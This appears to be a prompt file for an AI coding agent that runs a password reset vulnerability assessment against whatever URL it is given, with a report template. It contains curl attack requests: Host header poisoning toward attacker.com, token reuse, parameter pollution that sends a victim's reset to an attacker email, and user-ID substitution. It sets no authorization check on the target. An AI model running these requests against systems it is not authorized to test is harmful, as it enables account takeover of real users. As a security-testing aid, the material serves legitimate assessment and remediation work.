# Password Reset — Password Reset Flow Vulnerabilities

Target: $ARGUMENTS

Execute a full password reset vulnerability assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "password-reset"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find password reset functionality:
- /forgot-password, /reset-password, /password/reset, /account/recover
- "Forgot password?" link on login page
- API: POST /api/auth/forgot, POST /api/password/reset

---

## Phase 3 — Attack

### Attack 1 — Host Header Poisoning
Inject attacker host in Host header during reset request. If reset link is built from Host header:
```bash
curl -s -X POST https://target.com/forgot-password \
  -H "Host: attacker.com" \
  -d "email=victim@example.com"

curl -s -X POST https://target.com/forgot-password \
  -H "Host: target.com" \
  -H "X-Forwarded-Host: attacker.com" \
  -d "email=victim@example.com"
```
If victim receives reset link pointing to attacker.com = Host header injection.

### Attack 2 — Token Predictability
Request multiple reset tokens for your own email. Analyze them:
- Are they timestamp-based?
- Sequential or incrementing?
- MD5/SHA1 of email+timestamp?

### Attack 3 — Token Reuse
Use a reset token after it has already been used:
```bash
# Step 1: Request reset, use token to change password
# Step 2: Try the same token again
curl -s -X POST https://target.com/reset-password \
  -d "token=USED_TOKEN&password=NewPass123"
```

### Attack 4 — Token in Referer Leak
After clicking reset link, if the page loads external resources (analytics, fonts, images), the token in the URL will be sent in the Referer header to those external domains.

### Attack 5 — No Token Expiry
Request a reset token, wait 24-48 hours (simulate), then use it:
```bash
curl -s -X POST https://target.com/reset-password \
  -d "token=OLD_TOKEN&password=NewPass123"
```

### Attack 6 — Parameter Pollution / Account Confusion
```bash
# Send reset for two emails:
curl -s -X POST https://target.com/forgot-password \
  -d "email=victim@example.com&email=attacker@example.com"

# Try array syntax:
curl -s -X POST https://target.com/forgot-password \
  -H "Content-Type: application/json" \
  -d '{"email":["victim@example.com","attacker@example.com"]}'
```
If token is sent to attacker's email but resets victim's account = account takeover.

### Attack 7 — User ID / Account Substitution in Reset URL
If reset URL contains user identifier: `/reset?token=TOKEN&uid=12345`
Change uid to another user's ID while using your own valid token:
```bash
curl -s "https://target.com/reset?token=YOUR_VALID_TOKEN&uid=VICTIM_ID"
```

### Attack 8 — Response Body Token Leakage
Check if token is returned in the API response body or headers:
```bash
curl -s -X POST https://target.com/api/forgot-password \
  -H "Content-Type: application/json" \
  -d '{"email":"your@email.com"}' | grep -iE "token|reset|link"
```

---

## Phase 4 — Confirm

Confirmed if:
- Reset link delivered to attacker-controlled domain (Host header injection)
- Used token accepted again for another password change
- Token works for a different user's account
- Token returned in API response body

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Password Reset vulnerabilities on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Password Reset Vulnerability — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which flaw, what attacker can accomplish}

## Vulnerable Endpoint
{URL}

## Proof of Concept

### Curl Command
```bash
{exact curl command}
```

### Raw HTTP Request
```
{full request}
```

### Response / Evidence
```
{response or outcome confirming the vulnerability}
```

## Attack Flow
1. {Step 1}
2. {Step 2}
3. {Account compromise}

## Impact
{Concrete — full account takeover for any user by manipulating password reset flow}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
{Specific — use cryptographically random tokens, bind token to user server-side, expire after single use and time limit, never use Host header to build reset URLs}
```

---

## Phase 6 — Self-Update

Append new confirmed attack techniques to C:\Users\Harikrishna_Valugond\.claude\commands\password-reset.md.
